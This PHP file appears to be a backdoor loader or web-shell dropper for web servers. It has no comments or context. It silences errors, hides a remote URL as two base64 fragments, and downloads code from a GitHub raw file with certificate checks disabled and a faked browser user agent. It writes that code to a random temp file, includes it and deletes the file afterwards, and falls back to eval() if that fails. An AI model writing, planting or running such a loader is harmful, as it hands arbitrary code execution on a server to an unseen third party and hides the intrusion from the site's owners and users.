<?php
error_reporting(0);
ini_set('display_errors', 0);

function getRemoteContent($url) {
    if (function_exists('curl_init')) {
        $ch = curl_init();
        curl_setopt_array($ch, [
            CURLOPT_URL => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            CURLOPT_TIMEOUT => 10
        ]);
        $data = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($httpCode == 200 && !empty($data)) {
            return $data;
        }
    }
    if (ini_get('allow_url_fopen')) {
        return file_get_contents($url);
    }
    return null;
}

$part1 = 'aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL2JsZWFjaGNoYW4vbH';
$part2 = 'VmeXl0YXJvL3JlZnMvaGVhZHMvbWFpbi9zYW5qaS8zLnR4dA==';
$url = base64_decode($part1 . $part2);

$code = getRemoteContent($url);

if (empty($code)) {
    die('Gagal mengambil konten.');
}

$tempDir = sys_get_temp_dir();
if (is_writable($tempDir)) {
    $tempFile = $tempDir . '/tmp_' . uniqid(mt_rand(), true) . '.php';
    if (file_put_contents($tempFile, $code) !== false) {
        register_shutdown_function(function() use ($tempFile) {
            if (file_exists($tempFile)) unlink($tempFile);
        });
        include $tempFile;
        exit;
    }
}

eval('?>' . $code);
?>
